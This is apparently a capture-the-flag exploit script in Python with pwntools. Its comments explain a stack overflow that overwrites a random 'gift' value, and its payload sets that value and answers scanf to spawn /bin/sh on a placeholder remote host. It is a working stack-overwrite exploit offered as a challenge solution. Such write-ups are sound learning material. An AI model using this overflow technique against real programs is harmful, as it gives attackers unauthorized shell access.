#!/usr/bin/env python3
# PWN2 exploit
#   Binary: x86-64, No PIE (base 0x400000), NX, partial RELRO, no canary, not stripped
#
# Vuln: init() reads 4 random bytes from /dev/urandom into int `gift` @ rbp-0x4.
#       main() then does:
#         read(0, buf1 @ rbp-0xc0, 0xc0)   # 192 bytes, fills whole 0xc0 frame
#         read(0, buf2 @ rbp-0x60, 0x50)   # 80 bytes
#         scanf("%d", &key)
#         if (gift == key) system("/bin/sh")
#       The 192-byte read overwrites `gift` at offset 0xbc (188), so we control it.
#
# Exploit: set gift = key via buf1[188:192], then scanf the same decimal value.

from pwn import *

host = "CHALLENGE_HOST"   # TODO: fill actual remote host
port = 9997               # TODO: fill actual remote port

context(arch='amd64', os='linux', log_level='debug')
elf = ELF('./pwn')

key = 0x12345678          # any int < 2^31 (scanf %d reads signed decimal)

def solve(io):
    payload  = b'A' * 188               # buf1[0..187]
    payload += p32(key)                 # buf1[188..191] -> gift (4-byte LE)
    payload += b'B' * 80                # buf2 filler (passcode)
    payload += str(key).encode() + b'\n'  # scanf("%d")
    io.send(payload)                    # one-shot, avoids read race

if args.LOCAL:
    io = process('./pwn')
else:
    io = remote(host, port, ssl=True, sni=host)

solve(io)
io.interactive()
